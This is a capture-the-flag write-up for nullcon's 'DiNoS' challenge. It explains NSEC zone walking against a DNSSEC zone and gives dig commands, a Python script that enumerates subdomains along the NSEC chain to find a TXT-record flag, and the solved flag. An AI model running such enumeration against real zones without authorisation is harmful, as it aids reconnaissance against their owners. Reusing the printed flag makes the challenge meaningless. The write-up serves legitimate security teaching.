## Challenge Description
>Some flag escaped its enclousure. Now it is mixed up with the herd(dinos.nullcon.net). Can you spot it?

> Verify you can visit the DiNoS: dig @ip -p 5052 TXT "verify.enodns.nullcon.net"

> 52.59.124.14:5052 
---

### Reconnaissance

Step 1: Verify Connectivity

First, I tested the DNS server connectivity:

```bash
dig @52.59.124.14 -p 5052 TXT verify.enodns.nullcon.net
```

**Response:**
```
verify.enodns.nullcon.net. 3600 IN TXT "connection_successful_Have_Fun_With_our_DiNoS_Challenge"
```

Successfully connected! The challenge is on.

Step 2: Exploring DNSSEC Records

The hint mentioned a "herd" suggesting many DNS records. I checked for DNSSEC implementation by querying a non-existent subdomain:

```bash
dig @52.59.124.14 -p 5052 +dnssec TXT nonexistent.dinos.nullcon.net
```

**Key Findings:**

1. **SOA Record:** Serial number `515` - indicating approximately 515 DNS records
2. **NSEC Records Present:** The response contained NSEC records in the authority section:

```
nniiq2i82xmmcgm9shuxbh24cwfpwfujfidvurdotjdn2gvpezl8rk4j972e.dinos.nullcon.net. 900 IN NSEC 
nt3lvwncawi6lwglnmxsxzufoac3ynfps9fcfc8rnwsqixuciw5z8hcgnlmq.dinos.nullcon.net. TXT RRSIG NSEC
```

### Vulnerability: NSEC Zone Walking

**What is NSEC?**  
NSEC (Next Secure) records are part of DNSSEC that prove non-existence of DNS records. However, they inadvertently create a linked list of all domain names in the zone by pointing to the "next" valid domain.

**The Vulnerability:**  
By following the chain of NSEC records, we can enumerate ALL subdomains in the zone without needing a zone transfer (AXFR). This is called "NSEC zone walking."

### Exploitation

1. Start with the base domain: `dinos.nullcon.net`
2. Query for NSEC records to discover the next domain in the chain
3. Check each domain's TXT record for the flag
4. Repeat until the flag is found


```python
#!/usr/bin/env python3
"""
DiNoS CTF Challenge Solver
Uses NSEC zone walking to find the hidden flag
"""

import subprocess
import re
import sys

# DNS server configuration
SERVER = "52.59.124.14"
PORT = "5052"
BASE_DOMAIN = "dinos.nullcon.net"

def query_dns(record_type, domain):
    """Query DNS server and return the output"""
    cmd = ["dig", f"@{SERVER}", "-p", PORT, record_type, domain]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
        return result.stdout
    except subprocess.TimeoutExpired:
        print(f"[!] Timeout querying {domain}")
        return ""
    except Exception as e:
        print(f"[!] Error querying {domain}: {e}")
        return ""

def get_next_domain(current_domain):
    """Extract the next domain from NSEC record"""
    output = query_dns("+dnssec", current_domain)
    
    # Look for NSEC record pattern
    # Format: current.domain. TTL IN NSEC next.domain. ...
    pattern = rf"{re.escape(current_domain)}\.?\s+\d+\s+IN\s+NSEC\s+([^\s]+)"
    match = re.search(pattern, output, re.IGNORECASE)
    
    if match:
        next_domain = match.group(1).rstrip('.')
        return next_domain
    return None

def check_for_flag(domain):
    """Check if domain contains the flag in TXT record"""
    output = query_dns("TXT", domain)
    
    # Look for TXT record with flag pattern
    if "ENO{" in output:
        # Extract the TXT record content
        txt_pattern = r'"([^"]*ENO\{[^}]+\}[^"]*)"'
        match = re.search(txt_pattern, output)
        if match:
            return match.group(1)
    return None

def main():
    print("[*] DiNoS CTF Challenge - NSEC Zone Walking")
    print(f"[*] Target: {SERVER}:{PORT}")
    print(f"[*] Domain: {BASE_DOMAIN}")
    print("[*] Starting zone enumeration...\n")
    
    current_domain = BASE_DOMAIN
    visited = set()
    count = 0
    
    while current_domain and current_domain not in visited:
        visited.add(current_domain)
        count += 1
        
        # Progress indicator
        if count % 10 == 0:
            print(f"[*] Checked {count} domains...", end='\r')
        
        # Check current domain for flag
        flag = check_for_flag(current_domain)
        if flag:
            print(f"\n\n[+] FLAG FOUND!\n")
            print(f"[+] Domain: {current_domain}")
            print(f"[+] Flag: {flag}\n")
            return
        
        # Get next domain from NSEC chain
        next_domain = get_next_domain(current_domain)
        if not next_domain:
            print(f"\n[!] No more domains found after {count} queries")
            break
        
        current_domain = next_domain
    
    print(f"\n[!] Zone walk completed. Checked {count} domains.")
    print("[!] No flag found.")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        sys.exit(1)
```


```bash
dig @52.59.124.14 -p 5052 TXT cvr5qjjwdqe9kp5dvu14g1krtnjswqtu9dqbajsigryd8rsf5xv95xa7tptv.dinos.nullcon.net
```

>`ENO{RAAWR_RAAAAWR_You_found_me_hiding_among_some_NSEC_DiNoS}`